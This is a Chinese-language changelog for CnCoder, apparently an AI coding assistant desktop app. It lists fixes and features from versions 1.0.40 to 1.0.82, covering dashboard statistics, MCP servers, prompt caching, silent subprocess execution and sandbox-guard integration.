## [1.0.82] - 2026-08-16

### 修复
- **右键文件"添加到对话"使用绝对路径**：改为相对路径（相对于项目根目录），避免 `@file:\\?\E:\...` 冗长路径
- **图片粘贴发送格式错误**：OpenAI 兼容 API 的 `convert_messages` 未正确处理 `ContentBlock::Image`，导致图片以错误格式发送，AI 无法识别

## [1.0.81] - 2026-08-16

### 修复
- **仪表盘 Token 使用统计为 0**：`Session::to_data()` 将 `events` 设为 `None` 导致仪表盘无法从事件读取 token 数，新增从 `agent_loop_state.total_input_tokens`/`total_output_tokens` 回退读取
- **run_python 工具调用窗口弹窗**：`os_sandbox.rs` 中 `execute_in_sandbox` 只使用了 `CREATE_NO_WINDOW`，补充 `DETACHED_PROCESS` 标志双重保障静默执行

## [1.0.80] - 2026-08-16

### 修复
- **run_python 调用时窗口弹窗**：修复 `process_tree.rs` 中 `run_command_windows` 函数创建 `std::process::Command` 时缺少 `CREATE_NO_WINDOW` 标志，导致 Python 解释器执行时弹出控制台窗口

## [1.0.79] - 2026-08-16

### 修复
- **Markdown 有序列表渲染**：添加 `preprocessMarkdown` 预处理函数，将中文序号格式（`1、`）转换为标准 Markdown 有序列表语法（`1. `），使 `react-markdown` 正确识别并渲染带编号徽标的步骤列表
- **li 内 p 标签 Flex 布局错位**：修复 CSS 中 `.md-list-li > p` 的 `margin: 0` 和 `min-width: 0`，消除 `<p>` 在 Flex 容器中独占一行导致的编号徽标与内容错位
- **会话统计格式优化**：统一 `session_stats` 输出格式，添加千分位分隔符、空格分隔、统一使用中文标点

## [1.0.78] - 2026-08-16

### 修复
- **工具调用窗口闪退**：排查并修复了多处进程创建时缺少 `CREATE_NO_WINDOW` 标志的问题，涵盖 `overnight.rs`（Git/Rustc/PowerShell 检测）、`setup_hints.rs`（Git/Node/Rustc/Cargo 检测）、`hooks.rs`（Hook 执行）、`updater.rs`（更新脚本启动），所有子进程调用均改为静默方式，不再弹出命令行窗口

## [1.0.77] - 2026-08-16

### 优化
- **仪表盘重新布局**：固定两列布局，左列纵向排列"任务进度"和"最近活动"，右列纵向排列其余5项，不再使用 CSS Grid 自动流式排列

## [1.0.76] - 2026-08-16

### 修复
- **修复仪表盘打开时会话消失**：右侧面板在仪表盘模式下不再卸载 ChatPanel 组件，改用 CSS `hidden` 类隐藏，保留所有 React 状态（会话标签页、聊天记录等）
- **修复重启时只恢复活动标签页**：ChatPanel 持久化当前打开的会话 ID 列表到 `localStorage`，下次启动时仅恢复这些标签页，不加载全部历史会话。关闭时有 D1/D2 两个标签页，打开时还是这两个，空会话被忽略

## [1.0.75] - 2026-08-16

### 修复
- **彻底修复文件读取截断问题**：移除 `read_file` 和 `read_file_lines` 工具内部的 `truncate_output_smart` 二次截断调用，工具返回原始完整内容，由高层上下文预算系统统一管理截断，消除模型端看到的"前N行已省略"混乱输出
- **增大上下文预算**：`DEFAULT_TOKEN_BUDGET` 从 200K 提升到 300K，`SINGLE_OUTPUT_MAX_FRACTION` 从 0.30 提升到 0.50，`max_tool_result_chars` 从 200K 提升到 500K，为大型文件读取提供更多空间
- **支持多编码文件读取**：`read_file` 改用 `decode_output` 替代 `String::from_utf8`，支持 UTF-8/GBK/Shift_JIS/Big5 等多种编码的中文文件，不再因编码问题报错

## [1.0.74] - 2026-08-16

### 修复
- 修复已授权工具（全权模式）仍不能读取项目根目录外文件的问题：`resolve_path` 中已授权工具不再强制要求路径在项目根目录内，仅保留路径遍历和受保护文件检查
- 隐藏模型空响应告警消息：空响应由内部重试机制处理，无需展示给用户，改为仅记录 warn! 日志

## [1.0.73] - 2026-08-16

### 修复
- 修复 `grep_search` 和 `search_content` 的 fallback 路径仅支持 UTF-8 编码的问题：改用 `decode_output` 替代 `tokio::fs::read_to_string`，支持 GBK、Shift_JIS、Big5 等多编码文件的搜索
- 修复 `read_file_lines` 缺少二进制文件检测的问题：新增前 8KB null 字节检查，对二进制文件返回明确错误提示而非模糊的读取失败
- 为 `search_content` fallback 路径添加 `truncate_output_smart` 截断，防止返回过长结果
- 为 `read_file` 添加 `truncate_output_smart` 截断，确保输出符合上下文预算
- 修正 `truncate_output_smart` 参数名 `max_chars` → `max_bytes`，消除"按字符截断"的语义误导（实际始终按字节截断）

## [1.0.72] - 2026-08-15

### 修复
- 修复 few-shot 示例中硬编码的 Linux 绝对路径导致 AI 误以为在 Linux 环境的问题：所有示例工具调用参数中的 `/home/user/project/` 前缀和 `/home/user/project` 路径已改为相对路径 `src/main.rs` 和 `.`
- 在系统提示词的环境信息中新增操作系统类型（Windows/Linux/macOS）和项目目录路径，避免 AI 对运行环境做出错误假设

## [1.0.71] - 2026-08-15

### 修复
- 修复模型输出内容重复显示的问题：`rebuildDisplayItemsFromEvents` 和 `appendEvents` 中 `inference_complete`、`system`、`command_output` 等 12 种事件类型通过 fall-through 误落入 `session_stats` 分支，创建了 `system` 类型显示项，导致与 `token` 事件流创建的 `assistant` 类型显示项内容重复；修复为将 `session_stats` 单独列出，其余事件类型仅 `flush` 不产生显示项

## [1.0.70] - 2026-08-15

### 修复
- 修复任务完成总结卡片重复显示的问题：`session_stats` 事件插入 `system` 类型显示项后，`done` 事件去重检查 `items[length-1]?.type !== "task_summary"` 失效；改为 `items.some(item => item.type === "task_summary")` 全局检索，确保不受中间事件干扰
- 修复任务完成总结卡片重复显示的问题（`appendEvents` 同步修复）

### 改进
- 会话统计行格式优化：改为 `📊 本轮对话：输入{}/输出{} tokens，估费¥{:.3}元，{} 工具调用, {} 轮迭代。`，更清晰易读
- 会话统计行渲染改为斜体无边框样式，与普通系统消息区分

## [1.0.69] - 2026-08-15

### 改进
- Markdown 渲染新增表格细边框样式（`table/th/td` 边框 + 交替行色），使表格内容更清晰易读
- 任务完成总结卡片标题改为「文件变动」，按钮改为图标+悬浮文字显示（`title` 属性），界面更紧凑

### 修复
- 修复任务完成总结卡片中同一文件同时出现相对路径和绝对路径时被计为两个文件的问题：新增前端去重逻辑，按文件名去重并保留相对路径

## [1.0.68] - 2026-08-15

### 修复
- 修复关闭再打开 App 时聊天历史只显示最新一轮对话的问题：`send_message` 中每轮开始前清空 `current_events` 导致上一轮的事件（user/token/tool_call 等）全部丢失，`persist_session_snapshot` 只保存了最新一轮事件；修复为从已保存的会话文件加载历史事件并追加到 `current_events` 中，确保所有轮次的事件被累积保存和恢复
- 修复模型调用错误 `Invalid 'tools[155].function.name': string does not match pattern`：MCP 工具名通过 `format!("mcp__{}__{}", server_name, tool_name)` 生成时，`server_name` 可能包含点号、冒号等非法字符，不符合 LLM API 要求的 `^[a-zA-Z0-9_-]+$` 格式；新增 `sanitize_tool_name` 函数将非法字符替换为下划线，并在工具名生成、注册、前缀过滤、服务器匹配等所有相关位置应用清洗

## [1.0.67] - 2026-08-15

### 改进
- 迭代进度显示改为斜体无边框样式，每 5 次迭代显示一次，减少信息冗余
- 调整边框颜色：深色主题 `--border` 改为 `#4a4a4a`（深灰），浅色主题改为 `#a0a8b4`（淡灰），提升边框可见性

## [1.0.66] - 2026-08-15

### 改进
- 对话完成总结卡片（TaskSummaryCard）去掉浅灰背景色，改为纯边框样式，解决灰白背景上灰白字体看不清的问题
- 用户消息和系统消息均改为通过 ReactMarkdown 渲染，所有 markdown 内容（标题、列表、代码块、加粗等）在会话中都以最终渲染效果显示

### 修复
- 修复 TaskSummaryCard 背景色 `bg-surface-active/40` 太浅导致灰白字看不清的问题，改为 `border-border/70` 纯边框

## [1.0.65] - 2026-08-15

### 改进
- 仪表盘布局优化：7 个卡片改为 `auto-rows-auto items-start` 流式布局，各卡片按内容自适应高度，不再强制等高拉伸

## [1.0.64] - 2026-08-15

### 修复
- 修复仪表盘成本估算今日/本周/本月为 0 的问题：根因是 `Session::to_data()` 不持久化 events，`get_dashboard_stats` 从事件中读取 `cost_usd` 永远为空；修复为从已持久化的 `agent_loop_state.total_cost_usd` 回退读取
- 将成本估算中的美元符号 `$` 全部改为人民币符号 `￥`（后端 `currency` 字段从 `"$"` 改为 `"CNY"`，StatusBar 和 SessionStats 消息中的硬编码 `$` 改为 `¥`）

### 分析
- 全面分析设置功能（Settings.tsx），确认 9 个标签页（模型/Agent/安全/工具/MCP/Hooks/服务器/外观/项目）及所有后端命令均正常，包括：
  - 模型配置：提供商切换、API Key 管理、连接测试、首次配置向导、自定义提供商
  - MCP 管理：添加/删除/重载/环境变量
  - Hooks 管理：添加/删除/启用切换
  - 安全设置：工具权限管理
  - 外观主题：深色/浅色/高对比度
  - 国际模型开关、提供商排序、面板宽度可拖拽等

## [1.0.63] - 2026-08-15

### 修复
- 修正 MCP 推荐列表中无法安装的包名：Docker 从 `@anthonymdowney/mcp-server-docker` 改为 `mcp-server-docker`（原包不存在于 npm）
- 修正 Tavily Search 从 `tavily-mcp@latest` 改为官方包 `@tavily/mcp`（原为社区包，非官方推荐）
- 修正 npm 搜索从 `mcp-server-npm-search` 改为 `mcp-server-npms`（原包不存在于 npm）

## [1.0.62] - 2026-08-14

### 新增
- 一体化窗口方案：隐藏系统原生标题栏，由 App 绘制自定义标题栏
- 新增 `WindowControls` 组件，提供最小化/最大化还原/关闭窗口按钮
- 窗口标题栏支持双击最大化/还原，拖拽区域移动窗口
- 窗口控件按钮在深色/浅色主题下均适配主题色，关闭按钮悬停时显示红色背景

### 变更
- 导航栏和工具栏按钮顶到窗口最顶端，内容区域最大化利用

### 修复
- 为 `capabilities/default.json` 添加 `core:window` 相关权限（`allow-minimize`、`allow-toggle-maximize`、`allow-close`、`allow-start-dragging`、`allow-is-maximized` 等），使窗口控件按钮和拖拽功能正常生效
- 移除 `TitleBar.tsx` 中无效的 `data-tauri-drag-region="false"` 属性，Tauri 会自动排除拖拽区域内的交互元素

## [1.0.61] - 2026-08-14

### 新增
- CLI 多行输入支持（输入 ` ``` ` 或 ` ''' ` 进入多行模式）
- `/help <cmd>` 详细帮助（每个命令都有详细用法说明）
- `/history` 显示最近使用的命令历史
- `--no-save` 标志（退出时不自动保存会话）
- `--output <file>` 标志（将单次执行输出写入文件）
- `--output <file>` 标志（将 headless 模式输出写入文件为 JSON）
- 思考进度指示器（Spinner 动画，2秒无输出时显示）
- `--verbose` 详细模式（显示 AgentLoop 状态变更、迭代进度、完整思考内容）

### 修复
- `--no-save` 标志现在实际跳过会话保存和记忆提取
- 更新 completer 补全列表，覆盖所有斜杠命令

## [1.0.60] - 2026-08-14

### 变更
- 更换项目 LOGO 图标和 ICO 图片
- 修复桌面快捷方式图标不显示新图标的问题：使用 Tauri CLI 的 `icon` 命令从 256x256 PNG 源生成多分辨率 ICO 文件（包含 32x32~256x256 多种尺寸），确保 Windows 桌面快捷方式正确显示红色新图标
- 调整浅色模式聊天框右侧垂直话题导航圆点样式：非当前轮次圆点改为空心圆点（透明背景 + 青色边框），当前高亮圆点保持实心青色不变
- DeepSeek 提供商模型列表仅保留 `deepseek-v4-pro` 和 `deepseek-v4-flash`，移除 `deepseek-v3.2-exp`、`deepseek-chat`、`deepseek-reasoner`
- 更新 DeepSeek 模型定价表，参考官方定价页面（https://api-docs.deepseek.com/zh-cn/quick_start/pricing/）精确计算成本
- 修复仪表盘成本估算显示为 $0.00 的问题：`formatCost` 对极小值（< $0.01）显示 6 位小数，避免 DeepSeek 低价模型成本被截断
- 移除 Brave Search MCP 推荐（大陆访问受限）

## [1.0.59] - 2026-08-13

### 新增
- MCP 服务器添加表单新增"API Key"输入字段（Key 名称 + 密码框），用户可直接在界面输入 API Key 并保存，无需手动编辑 `.env` 文件
- 新增后端 `get_mcp_configs` 命令，前端加载已持久化的 MCP 配置（含环境变量）
- MCP 服务器列表显示"已配置"标记和已保存的环境变量名称（`KEY=****`）

### 变更
- 更新 MCP 示例说明，标注 API Key 可直接在表单中填写

## [1.0.58] - 2026-08-13

### 变更
- 将 MCP 推荐示例从 Brave Search 替换为 Tavily Search（`tavily-mcp`），因 Brave Search 在大陆网络环境下不可用
- Tavily Search 提供 `tavily-search` 和 `tavily-extract` 两个工具，免费额度每月 1000 次搜索，国内镜像 `api.tavily.cn` 可用
- 更新 `.env.example` 中 Tavily 环境变量说明

## [1.0.57] - 2026-08-13

### 修复
- 修复 MCP 工具注册时 `tool_definitions` 返回的工具有重复名称导致模型 API 报错 `Tool names must be unique`：在 `tool_definitions` 和 `refresh_mcp_tools` 中增加名称去重逻辑，确保发送给模型的工具列表始终无重复
- `tool_definitions` 锁定快照前先按名称去重，`refresh_mcp_tools` 结束后执行最终去重校验

## [1.0.56] - 2026-08-13

### 修复
- 修复 MCP 工具重复注册导致模型 API 报错 `Tool names must be unique`：`refresh_mcp_tools` 和 `register_mcp_tools_from_cache` 在重新获取 MCP 工具前未从 `self.tools` 移除该服务器旧的工具定义
- 修复 Brave Search 示例缺少 API Key 说明

## [1.0.55] - 2026-08-13

### 修复
- 替换 Puppeteer MCP 示例：`@ratiofu/mcp-puppeteer` 在 Windows + Node.js v24 上有 ESM 加载 bug（`import()` 未使用 `pathToFileURL`），改用 `mcp-server-npm-search`

## [1.0.54] - 2026-08-13

### 新增
- MCP 配置持久化：安装/卸载 MCP 服务器后自动保存/删除配置，重启后自动恢复
- 持久化 MCP 服务器在应用启动时自动加载并连接（30 秒超时）

### 修复
- 移除 `cmd.exe /c` 包装代码：`resolve_command_path` 已返回正确路径，`Command::new` 可直接处理 `.cmd` 文件
- 修复前端 MCP 列表显示：以 `get_mcp_server_status` 返回的数据为主要来源，`list_plugins` 仅用于获取内置 MCP 服务器

## [1.0.53] - 2026-08-13

### 修复
- 添加 MCP 安装成功后的成功提示 Toast
- 修复 Puppeteer MCP 示例命令：`puppeteer-mcp-server` 已废弃，改用 `@ratiofu/mcp-puppeteer`

## [1.0.52] - 2026-08-13

### 修复
- 修复 MCP 工具定义反序列化错误：MCP 协议标准输入 Schema 字段名为 `inputSchema`（驼峰），添加 `#[serde(rename)]` 注解匹配协议规范

## [1.0.51] - 2026-08-13

### 修复
- 修复 Settings 中 Fetch MCP 服务器示例命令错误：`@modelcontextprotocol/server-fetch` 不存在于 npm，改用 `uvx mcp-server-fetch`（Python 包）

## [1.0.50] - 2026-08-13

### 修复
- 修复 MCP 服务器安装时弹 CLI 窗口的问题（`resolve_command_path` 中 `where.exe` 未添加 `CREATE_NO_WINDOW`）
- 修复 MCP 子进程 stderr 管道未消费导致缓冲区满阻塞、进程退出、报"关闭了 stdout"的问题
- 添加 MCP 子进程 stderr 后台捕获机制，失败时输出 stderr 日志以辅助排查
- 确认内置 MCP 服务器（Memory/GitHub/SQLite/Filesystem）为原生 Rust 实现，无需外部子进程，始终可用

## [1.0.49] - 2026-08-13

### 新增：内置 MCP 服务器系统（Memory / GitHub / SQLite / Filesystem）

> 新增 4 个内置 MCP 服务器，以原生 Rust 实现，无需外部子进程或配置，开箱即用。

#### 新增内容

- **内置 MCP 架构**：新增 `builtin_mcp.rs` 模块，实现内置 MCP 服务器注册与执行路由
- **Memory MCP**（`builtin_memory`）：跨会话持久化记忆系统，支持 `remember`/`recall`/`forget`/`list_memories`/`search_memories` 5 个工具，数据存储在 `~/.cncoder/builtin-memory.json`
- **GitHub MCP**（`builtin_github`）：GitHub API 集成，支持 `list_repos`/`list_issues`/`get_issue`/`search_code`/`list_pull_requests`/`get_pull_request`/`create_issue` 7 个工具，支持 `GITHUB_TOKEN` 环境变量认证
- **SQLite MCP**（`builtin_sqlite`）：SQLite 数据库只读查询，支持 `query`/`list_tables`/`describe_table`/`list_databases` 4 个工具，参数化查询防注入
- **Filesystem MCP**（`builtin_filesystem`）：沙箱化文件访问，支持 `read_file`/`list_directory`/`search_files`/`get_file_info`/`read_file_lines` 5 个工具，限制在项目目录内

#### 修改文件

- `crates/cncoder-tools/src/builtin_mcp.rs`：新增，实现 4 个内置 MCP 服务器共 21 个工具
- `crates/cncoder-tools/src/executor.rs`：在 `execute_mcp_tool` 中添加 `builtin_` 前缀路由
- `crates/cncoder-tools/src/registry.rs`：在 `register_builtin_tools` 中注册内置 MCP 工具
- `crates/cncoder-tools/src/lib.rs`：导出 `builtin_mcp` 模块
- `crates/cncoder-tools/Cargo.toml`：添加 `rusqlite` 依赖

## [1.0.48] - 2026-08-12

### 新增：权限模式自动联动工具权限策略

> 选择安全与沙箱中的"全权/严格/推荐/宽松"权限模式时，自动设置所有工具的权限策略，无需逐个手动调整。

#### 变更内容

- **权限模式联动逻辑**：选择权限模式时，根据 `risk_level` 自动设置 `tool_permissions`：
  - **全权**：所有工具 → 自动允许
  - **严格**：所有工具 → 需要确认
  - **推荐**：低/中风险 → 自动允许；高风险及以上 → 需要确认
  - **宽松**：Dangerous → 需要确认；其余 → 自动允许
- **模式描述更新**：各模式说明文字更准确反映实际行为
- 用户仍可手动微调单个工具的权限策略

#### 修改文件

- `gui/src/components/Settings.tsx`：权限模式 onChange 添加自动设置 tool_permissions 逻辑

## [1.0.47] - 2026-08-12

### 新增：移植 mattpocock-skills 高质量技能并重构现有技能体系

> 深度分析参考项目 mattpocock-skills-zh-CN 的精粹，移植了 8 个高质量技能（code-review、tdd、diagnosing-bugs、grilling、domain-modeling、to-spec、handoff、wait-what），并重构了全部 9 个现有技能（changelog-generator、create-plan、webapp-testing、codebase-migrate、gh-address-comments、gh-fix-ci、mcp-builder、sentry-triage、skill-creator），引入 User-invoked / Model-invoked 二分法体系。

### 变更内容

#### 方案B - 移植新技能（新增 8 个）

1. **code-review**：双轴审查（Standards + Spec），12 种 Fowler 代码异味检查，并行子代理
2. **tdd**：测试驱动开发，seam 概念、3 种反模式（Implementation-coupled / Tautological / Horizontal slicing）
3. **diagnosing-bugs**：6 阶段纪律化调试循环（Feedback Loop → Reproduce → Hypothesise → Instrument → Fix → Cleanup）
4. **grilling**：Design Tree 追问法，frontier 逐轮推进
5. **domain-modeling**：CONTEXT.md + ADR 领域模型，多 context 支持
6. **to-spec**：对话转 spec，含 Problem Statement / User Stories / Implementation Decisions / Testing Decisions / Out of Scope
7. **handoff**：会话压缩交接文档，含 suggested skills
8. **wait-what**：即时澄清请求，ASD-STE100 Simplified Technical English

#### 方案C - 重构现有技能（9 个）

1. **changelog-generator**：新增 `disable-model-invocation: true`、`argument-hint`；description 改为双目标描述
2. **create-plan**：同上，新增 `argument-hint: "要规划的任务描述"`
3. **webapp-testing**：新增 `disable-model-invocation: true`
4. **codebase-migrate**：同上，新增 `argument-hint: "迁移类型和范围描述"`
5. **gh-address-comments**：新增 `disable-model-invocation: true`，description 关联 code-review
6. **gh-fix-ci**：同上，description 关联 diagnosing-bugs
7. **mcp-builder**：新增 `disable-model-invocation: true`
8. **sentry-triage**：同上，description 关联 diagnosing-bugs
9. **skill-creator**：更新 frontmatter 模板（新增 `disable-model-invocation`、`argument-hint` 字段说明）；更新 Description 写法指南（区分 User-invoked / Model-invoked）

#### 借鉴的核心设计理念

- **User-invoked vs Model-invoked 二分法**：User-invoked 只能由人类调用，可调用 model-invoked 但不能调用其他 user-invoked
- **Description 双目标**：User-invoked 面向人类简洁说明；Model-invoked 面向 AI 包含丰富触发措辞
- **工具使用要点表格**：每个 skill 末尾统一添加工具映射表
- **技能间引用**：通过 prose invocation 引用其他 skill（如 `diagnosing-bugs` 引用 `code-review`）

#### 修改文件

- `skills/code-review/SKILL.md`：新增
- `skills/tdd/SKILL.md`：新增
- `skills/diagnosing-bugs/SKILL.md`：新增
- `skills/grilling/SKILL.md`：新增
- `skills/domain-modeling/SKILL.md`：新增
- `skills/to-spec/SKILL.md`：新增
- `skills/handoff/SKILL.md`：新增
- `skills/wait-what/SKILL.md`：新增
- `skills/changelog-generator/SKILL.md`：重构 frontmatter + description
- `skills/create-plan/SKILL.md`：重构 frontmatter + description
- `skills/webapp-testing/SKILL.md`：重构 frontmatter + description
- `skills/codebase-migrate/SKILL.md`：重构 frontmatter + description
- `skills/gh-address-comments/SKILL.md`：重构 frontmatter + description
- `skills/gh-fix-ci/SKILL.md`：重构 frontmatter + description
- `skills/mcp-builder/SKILL.md`：重构 frontmatter + description
- `skills/sentry-triage/SKILL.md`：重构 frontmatter + description
- `skills/skill-creator/SKILL.md`：更新模板字段说明和 Description 指南
- `README.md`：版本号更新
- `gui/package.json` / `gui/src-tauri/Cargo.toml` / `gui/src-tauri/tauri.conf.json`：版本号 v1.0.47

## [1.0.46] - 2026-08-12

### 修复：让「安全与沙箱」设置在 Agent 主流程中真正落地

### 变更内容

1. **沙箱守卫注入 Agent Loop**：此前 GUI 在 AppState 中初始化了 `sandbox_guard`，但从未调用 `agent.set_sandbox_guard()` 将其注入 Agent 主循环，导致 agent.rs 的 `check_sandbox_guard` 因 `sandbox_guard=None` 恒返回 `Ok(())`，`network_enabled=false` 与 `strict_mode` 在对话流程中形同虚设。现已在 `send_message` 中通过快照注入守卫，使危险命令/路径越界/网络白名单/严格模式在每次工具执行前真正生效。

2. **`http_request` 纳入网络访问管控**：`build_operation_request` 的网络工具映射补充 `http_request`，使 `network_enabled=false` 时 HTTP 请求也被拦截。

3. **`SandboxGuard` 支持克隆**：为 `SandboxGuard`/`PermissionManager`/`AuditLogger` 增加 `Clone` 派生，支持从 AppState 快照注入（审计日志为按次追加写，多实例共存安全）。

## [1.0.45] - 2026-08-11

### 变更：借鉴 pi-app 的 prompt 构造与输出格式化，全面改用 XML 结构化标签提升输入缓存命中率

> 深度分析参考项目 pi-app 的 prompt 构造策略（高输入缓存命中率）和输出格式化方案，将系统提示、压缩摘要、文件引用、引用展开等全部改为 XML 结构化标签格式，消除 Markdown 标题的不确定性，显著提升 LLM prefix cache 命中率。同时新增文件操作追踪（read_files/modified_files）和 XML 转义函数，确保结构化标签内容安全。

### 变更内容

1. **系统提示改用 XML 结构化标签**：`build_system_message` 和 `build_system_message_split` 中的 Markdown 分隔符（`--- 沙箱配置 ---`、`--- 开发者指令 ---` 等）全部替换为 XML 标签（`<sandbox_config>`、`<developer_instructions>`、`<project_instructions>`、`<directory_instructions>`、`<skills_metadata>`、`<project_context>`、`<repo_map>`），使系统提示结构更稳定确定，提升 LLM prefix cache 命中率。

2. **压缩摘要结构化改造**：`build_compaction_summary` 输出格式从 Markdown 列表（`[上下文摘要 - 压缩 #N]` + `## 已完成操作` + `- item`）改为 XML 结构化标签（`<compaction count="N">` + `<actions>`/`<decisions>`/`<tool_calls>`/`<user_intents>` 分组 + `<action>`/`<decision>` 等子标签），借鉴 pi-app 的 `<read-files>`/`<modified-files>` 格式新增文件追踪。

3. **文件引用格式统一**：`context_reference.rs` 中的引用标签从 `[文件: path]`/`[符号: name]` 改为 XML 标签（`<file path="path">`/`<symbol name="name">`/`<folder path="path">`/`<docs query="query">`/`<url href="url">`），包裹在 `<context_references>` 容器中，确保引用展开格式确定性。

4. **新增文件操作追踪**：在 `build_compaction_summary` 中遍历 assistant 消息的 `tool_calls`，提取 `read_file`/`write_file`/`edit_file` 等工具调用的文件路径，分别归入 `<read-files>` 和 `<modified-files>` 分组，帮助 LLM 快速定位关键文件。

5. **新增 XML 转义函数**：`escape_xml` 函数转义 `&`、`<`、`>`、`"`、`'` 为 XML 实体，确保所有标签内容安全，避免破坏 XML 结构。

6. **测试用例更新**：修复 4 个受格式变更影响的测试（`test_compact_preserves_recent_messages`、`test_compact_extracts_actions`、`test_compact_extracts_tool_summaries`、`test_compact_summary_structure`），更新断言以匹配新的 XML 格式。

#### 修改文件

- `crates/cncoder-core/src/context.rs`：系统提示改用 XML 标签；压缩摘要改为 XML 结构化格式；新增文件操作追踪；新增 `escape_xml` 函数；更新文档注释；修复 4 个测试
- `crates/cncoder-core/src/context_reference.rs`：引用标签改为 XML 格式；更新文档注释；修复测试用例

## [1.0.44] - 2026-08-11

### 变更：仪表盘响应时间/成本估算修正 + 标题栏显示完整路径

> 修复仪表盘「平均响应时间」错误地统计为会话总时长（曾出现 261.8 分钟）的问题，改为基于推理事件时间戳统计真实响应时长；成本估算由固定单价改为按模型官方定价（models.dev）逐次累加，并修正货币符号（美元用 `$`，人民币用 `¥`）；标题栏资源管理器上方由文件夹名改为完整路径。

### 变更内容

1. **平均响应时间修正**：`cncoder-core` 的 `InferenceStart`/`InferenceComplete` 事件新增 `created_at` 时间戳；后端 `get_dashboard_stats` 按会话配对推理开始/结束时间计算真实单次响应时长，新增 `avg_response_ms` 字段返回；前端不再用会话总时长（`updatedAt - createdAt`）近似，无数据时显示 `—`，小于 1 分钟以秒展示。
2. **成本估算改用官方定价**：后端不再使用固定 0.015/0.06 近似单价，改为累加各 `InferenceComplete` 事件携带的 `cost_usd`（该值由 `cncoder-models` 按 models.dev 官方分模型单价 + 缓存价计算），按会话创建日期归入今日/本周/本月。
3. **货币符号修正**：`CostEstimate.currency` 统一为 `$`（models.dev 为美元定价）；前端 `formatCost` 按货币映射符号（CNY/RMB → `¥`，其余 → `$`），消除「CNY $15.76」这类符号错位。
4. **标题栏显示完整路径**：`TitleBar` 左侧由仅文件夹名改为显示完整 `projectRoot` 路径，超长自动截断，悬停 `title` 显示完整路径；右侧按钮区 `shrink-0` 防挤压。

#### 修改文件

- `crates/cncoder-core/src/agent.rs`：`InferenceStart`/`InferenceComplete` 新增 `created_at` 时间戳并在发射处填充
- `crates/cncoder-cli/src/main.rs`：`InferenceStart` 模式匹配补 `..`
- `gui/src-tauri/src/lib.rs`：`DashboardStats` 新增 `avg_response_ms`；`get_dashboard_stats` 按官方定价累加成本、统计真实响应时长；移除 `estimate_dashboard_cost` 固定费率函数；`InferenceStart` 模式匹配补 `..`
- `gui/src/types/index.ts`：`DashboardStats` 新增 `avg_response_ms`
- `gui/src/components/Dashboard.tsx`：平均响应时间用后端真实值并优化展示；`formatCost` 货币符号映射修正
- `gui/src/components/TitleBar.tsx`：显示完整项目路径并截断防溢出

## [1.0.43] - 2026-08-11

### 变更：仪表盘接入真实数据 + 输入命中（缓存）统计

> 修复仪表盘中近似占位的数据：工具使用 Top 5 由会话事件真实工具调用统计支撑；最近活动并入真实工具调用记录；并修复国内模型（DeepSeek）缓存命中字段未捕获导致「输入命中」卡片不显示的问题。

### 变更内容

1. **真实工具使用统计**：后端 `get_dashboard_stats` 遍历会话事件中的 `ToolCallStarted`，聚合每种工具的真实调用次数，新增 `tool_usage` 字段返回；前端「工具使用 Top 5」不再依赖不存在的活动记录，改用真实统计。
2. **最近活动接入真实数据**：活动记录由「纯会话对话」扩展为「会话对话 + 真实工具调用」，按时间倒序取前 20 条，工具调用活动带工具名。
3. **DeepSeek 缓存命中解析**：`cncoder-models` 的 `Usage` 反序列化新增捕获 DeepSeek 的 `prompt_cache_hit_tokens` 字段并合并到 `cache_read_input_tokens`，使国内模型的输入命中（缓存）数据真实可用。
4. **输入命中卡片始终显示**：仪表盘「输入命中（缓存）」卡片不再因命中数为 0 而隐藏，始终展示命中 Token 数及占比（无命中时显示 0）。

#### 修改文件

- `crates/cncoder-models/src/types.rs`：Usage 反序列化捕获 DeepSeek `prompt_cache_hit_tokens`
- `gui/src-tauri/src/lib.rs`：`get_dashboard_stats` 新增 `tool_usage` 统计与真实工具调用活动
- `gui/src/types/index.ts`：新增 `ToolUsageEntry` 与 `DashboardStats.tool_usage`
- `gui/src/components/Dashboard.tsx`：工具使用 Top 5 用真实数据；输入命中卡片始终显示

## [1.0.42] - 2026-08-11

### 变更：窗口标题与标题栏显示优化

> 原生窗口标题在「CnCoder - AI编码助手」之后追加版本号；资源管理器上方的自定义标题栏只显示当前打开的文件夹名。

### 变更内容

1. **原生窗口标题追加版本号**：整个 App 的窗口标题由「CnCoder - AI编码助手」改为「CnCoder - AI编码助手-v{版本}」，版本号在启动时通过 `CARGO_PKG_VERSION` 动态追加。
2. **标题栏只显示文件夹名**：资源管理器上方的自定义标题栏去掉固定应用名「CnCoder」与版本号，改为仅显示当前打开的 `project_root` 文件夹名（取路径最后一段）；未打开项目文件夹时该位置留白。

#### 修改文件

- `gui/src-tauri/src/lib.rs`：setup 中设置窗口标题 `CnCoder - AI编码助手-v{版本}`
- `gui/src-tauri/tauri.conf.json`：窗口静态标题改为 `CnCoder - AI编码助手`
- `gui/src/components/TitleBar.tsx`：新增 `projectRoot` prop，标题栏仅显示文件夹名
- `gui/src/components/Layout.tsx`：向 TitleBar 传入 `config.project_root`

## [1.0.41] - 2026-08-10

### 新增：系统提示词三级分层，进一步提升输入缓存命中率

> 将原「静态前缀 + 动态后缀」两级拆分升级为「静态前缀 + 半动态中段 + 动态后缀」三级，并把项目技术栈检测、Skills 元数据等原本置于动态段的稳定内容前移至静态前缀，配合 Anthropic 多断点 cache_control，进一步提升重复输入的缓存命中率以降低成本。

### 变更内容

1. **三级拆分**：`PromptBuilder::build_system_message_split` 由返回两部分改为返回三部分 `(static, semi_dynamic, dynamic)`。
   - **Tier1 静态前缀**：系统提示词 / 沙箱配置 / 开发者指令 / 项目指令 / **项目技术栈检测（前移）** / **Skills 元数据（前移）**。会话期间几乎不变，最高缓存命中率。
   - **Tier2 半动态中段**：仓库符号地图 / 目录指令 / 输出风格指令 / 会话日期。偶尔变化，放入独立缓存断点，变化时不使静态前缀缓存失效。
   - **Tier3 动态后缀**：活跃规则 / 长期记忆 / checkpoint / mission。随带变化，置于最末不参与前缀缓存。
2. **Anthropic 多断点缓存**：`provider.rs` 中 Anthropic 的 system 块对前两个块（Tier1 + Tier2）各标记 `cache_control: ephemeral`，中段变化时只使中段之后的缓存失效，静态前缀仍可命中。
3. **技术栈/Skills 前移的收益**：二者为大块稳定内容，前移至静态前缀后显著扩大可缓存前缀，降低每轮 prefill 开销与费用。

#### 修改文件

- `crates/cncoder-core/src/context.rs`：`build_system_message_split` 改为三级返回并重分类内容
- `crates/cncoder-core/src/agent.rs`：按「静态 + 半动态 + 动态」三条系统消息组装，风格/日期移入半动态段
- `crates/cncoder-models/src/provider.rs`：Anthropic system 块对 Tier1/Tier2 标记 cache_control

## [1.0.40] - 2026-08-10

